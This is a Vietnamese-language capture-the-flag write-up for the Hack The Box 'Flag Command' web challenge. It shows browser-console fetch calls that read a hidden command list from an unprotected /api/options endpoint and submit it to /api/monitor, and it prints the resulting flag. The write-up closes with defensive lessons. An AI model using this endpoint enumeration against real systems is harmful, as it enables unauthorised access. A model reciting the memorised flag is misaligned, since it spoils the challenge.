## 🚩 Challenge: Flag Command (Web/Logic)

### 1. Phân tích

Khi truy cập vào trang web, chúng ta thấy một giao diện Terminal mô phỏng trò chơi phiêu lưu văn bản. Người chơi cần nhập các lệnh như `HEAD NORTH`, `SOUTH`... để tìm đường thoát khỏi khu rừng. Tuy nhiên, việc đi đúng đường rất mất thời gian và có thể dẫn đến kết quả `GAME_LOST`.

### 2. Source Code Review

#### Tệp `main.js`:

Lỗ hổng nằm ở hàm xử lý lệnh `CheckMessage()`. Hệ thống kiểm tra xem lệnh người dùng nhập vào có hợp lệ hay không dựa trên một danh sách các tùy chọn (`availableOptions`).

```javascript
async function CheckMessage() {
    // ...
    // Kiểm tra xem lệnh có nằm trong bước hiện tại HOẶC danh sách 'secret' không
    if (availableOptions[currentStep].includes(currentCommand) || availableOptions['secret'].includes(currentCommand)) {
        await fetch('/api/monitor', {
            method: 'POST',
            body: JSON.stringify({ command: currentCommand })
        })
        // ... xử lý kết quả thắng/thua từ server
    }
}

```

**Điểm yếu:**

1. Có một mảng các lệnh bí mật mang tên `'secret'`. Nếu nhập đúng lệnh này, server sẽ phản hồi kết quả đặc biệt (thường là Flag).
2. Biến `availableOptions` được khởi tạo thông qua hàm `fetchOptions()` gọi tới endpoint `/api/options`.

#### Tệp `commands.js`:

Trong phần giới thiệu game (`INFO`), có một manh mối nhỏ:

> *"...spot a gangly, grinning figure lurking in the shadows, muttering **'Xclow3n'** like some sort of deranged mantra..."*

Chuỗi `'Xclow3n'` là một gợi ý, nhưng chưa chắc là toàn bộ lệnh bí mật.

### 3. Các bước khai thác (Exploitation)

#### Bước 1: Khám phá API

Thay vì cố gắng đoán lệnh bí mật, chúng ta truy cập trực tiếp vào nguồn dữ liệu của nó. Mở **Browser Console (F12)** và gọi API để lấy danh sách toàn bộ các lệnh khả thi:

```javascript
fetch('/api/options')
    .then(res => res.json())
    .then(data => console.log(data));

```

#### Bước 2: Tìm Secret Command

Trong kết quả JSON trả về, trường `allPossibleCommands.secret` chứa một chuỗi rất dài:
`'Blip-blop, in a pickle with a hiccup! Shmiggity-shmack'`

#### Bước 3: Kích hoạt Flag

Bạn có thể nhập chuỗi này trực tiếp vào ô input của trò chơi hoặc dùng `fetch` để gửi yêu cầu POST giả lập như sau:

```javascript
fetch('/api/monitor', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ command: 'Blip-blop, in a pickle with a hiccup! Shmiggity-shmack' })
})
.then(res => res.json())
.then(console.log);

```

### 4. Kết quả

Server trả về một JSON object chứa Flag:
`{ message: "HTB{D3v3l0p3r_t00l5_4r3_b35t_wh4t_y0u_Th1nk??!_eb0e9a78fb2a31e876ae33c622b004d4}" }`

---

### 📝 Bài học rút ra:

* **Don't trust the client**: Không bao giờ để các thông tin nhạy cảm hoặc logic quan trọng hoàn toàn ở phía Client-side.
* **API Security**: Các endpoint như `/api/options` nếu không được bảo vệ sẽ tiết lộ toàn bộ kịch bản và các "cửa sau" (backdoor/secret commands) của ứng dụng.
* **Information Leakage**: Các chuỗi kỳ lạ trong mã nguồn hoặc tệp tĩnh (như `commands.js`) luôn là manh mối quan trọng trong Forensic và Web CTF.